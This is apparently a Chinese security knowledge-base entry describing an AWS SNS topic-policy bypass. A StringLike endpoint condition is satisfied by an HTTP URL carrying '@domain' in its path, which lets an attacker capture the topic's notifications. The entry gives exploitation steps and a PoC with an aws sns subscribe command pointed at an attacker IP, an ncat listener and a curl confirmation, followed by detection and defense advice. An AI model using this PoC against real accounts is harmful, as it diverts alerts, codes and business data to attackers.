---
id: cloud-cloud-iam-sns-subscribe-endpoint-wildcard-path-bypass
title: SNS 主题订阅条件 StringLike 后缀匹配绕过：HTTP 端点 URL 路径携带 @域名 通过校验并接收主题通知
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: sns-subscribe-endpoint-condition-wildcard-url-path-bypass
tags:
- cloud
- aws
- sns
- iam
- policy-condition
- bypass
- notification
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1155
  verified_at: '2026-12-13T12:33:01+08:00'
  notes: 已对照原文核对：StringLike 端点条件可用 http URL 路径携带 @域名 绕过，确认订阅后收到通知，与原文实测一致；未复测。
url: /docs/cloud/cloud-iam/cloud-cloud-iam-sns-subscribe-endpoint-wildcard-path-bypass/
draft: false
kb_aliases:
- SNS 订阅条件绕过
- sns:Endpoint StringLike
- SNS 通知劫持
- SubscribeURL 确认订阅
- 主题策略条件通配
---

## 一句话结论

当 SNS 主题策略允许广泛主体 `sns:Subscribe`，并用 `StringLike: {"sns:Endpoint": "*@corp.example"}` 之类条件把订阅端点限制为某域名邮箱时，攻击者改用 `http` 协议并把 `@corp.example` 放进 URL 路径（如 `http://<attacker>:<port>/@corp.example`），字符串通配条件依旧匹配，但 SNS 的确认请求与后续通知全部投递到攻击者服务器，导致主题消息被劫持。

## 原理

- 主题策略的 `Condition` 只是对请求参数做字符串匹配：`StringLike` 的 `*` 可匹配任意字符，`*@corp.example` 只要求端点字符串以 `@corp.example` 结尾，不校验它是邮箱还是 URL、也不校验 URL 主机归属。
- `sns:Endpoint` 的语义随 `sns:Protocol` 变化：protocol=email 时是邮箱地址；protocol=http/https 时是回调 URL。策略未同时限制 protocol 时，攻击者可自选 http。
- 合法的 HTTP URL 允许路径中出现 `@`；`http://<attacker-ip>:<port>/@corp.example` 的 scheme/host 均由攻击者控制，路径 `/@corp.example` 仅用于满足后缀匹配。SNS 的 `Endpoint must match the specified protocol` 校验只检查 URL 是否合法，不做域名归属校验。
- 订阅后 SNS 会向该端点 POST `SubscriptionConfirmation`，其中 `Token` 与 `SubscribeURL` 用于确认；攻击者读取自己收到的 JSON 并访问 `SubscribeURL`（或带 Token 调用 ConfirmSubscription）即可完成确认，无需拥有该域名的邮箱。
- 确认后主题的 `Notification` 消息会持续 POST 到攻击者端点，泄露原本只应到达企业邮箱/内部端点的告警、验证码或业务数据。

## 触发条件

- 主题策略对宽泛主体（如 `Principal: {"AWS": "*"}`）授予 `sns:Subscribe`；
- 限制条件使用 `StringLike` 等字符串通配匹配 `sns:Endpoint`，且未同时把 `sns:Protocol` 限制为 email；
- 攻击者拥有公网可访问的 HTTP 监听端点；主题中有敏感通知。

## 利用步骤

1. 获知主题 ARN 与策略（前端配置、接口、公开文档等）。
2. 以 http 协议订阅，端点设为 `http://<public-ip>:<port>/@<允许的域名>`。
3. 在公网服务器监听该端口，接收 `SubscriptionConfirmation` POST，提取 `SubscribeURL`/`Token`。
4. 访问 `SubscribeURL`（curl 即可）确认订阅。
5. 继续监听，接收 `Notification` 消息并解析敏感内容。

## PoC

```bash
aws sns subscribe --topic-arn arn:aws:sns:<region>:<account-id>:<topic> \
  --protocol http --notification-endpoint http://<attacker-ip>:<port>/@<allowed-domain>

# 攻击者服务器
ncat -lvvp <port>          # 收到 SubscriptionConfirmation，保存其中的 SubscribeURL
curl '<SubscribeURL>'      # 确认订阅
# 之后在同一端口收到 Notification
```

原文中还尝试过 `https://ip:port%23@domain`、`https://ip:port?a=@domain` 等形态，均因端点不符合 http 协议 URL 的合法性校验而失败；只有把 `@domain` 放在合法 URL 的路径中才同时满足协议校验与字符串条件。

## 变体与关联

- 变体：若策略把 protocol 也限制为 email，则需转向邮箱侧的绕过（相似域名邮箱、邮件转发、catch-all 域）而非本手法。
- 变体：同样的字符串后缀条件思路可用于其他以 URL/邮箱为条件的资源策略，核心是"条件匹配的是字符串，不是真实归属"。
- 关联：[[cloud-cloud-iam-sqs-queue-policy-anonymous-receive-message]]（消息服务公共资源策略导致的读取）、[[cloud-cloud-iam-s3-forallvalues-principalarn-absent-vacuous-list-bypass]]（同属 IAM Condition 语义误用）。

## 检测与防御

- 防御：`sns:Endpoint` 条件改用 `StringEquals` 精确端点列表；同时用 `StringEquals: {"sns:Protocol": "email"}` 限制协议；订阅动作只授权给明确的 IAM 主体，禁止 `Principal: "*"` 订阅。
- 检测：审计主题策略中的 `sns:Subscribe` + 宽泛 Principal + 端点字符串条件组合；监控 http/https 协议的 Subscribe 调用及指向非企业域名的端点；对异常订阅及时 `unsubscribe`。
- 响应：移除未授权订阅、轮换通知中出现过的敏感令牌、检查历史通知是否已泄露。
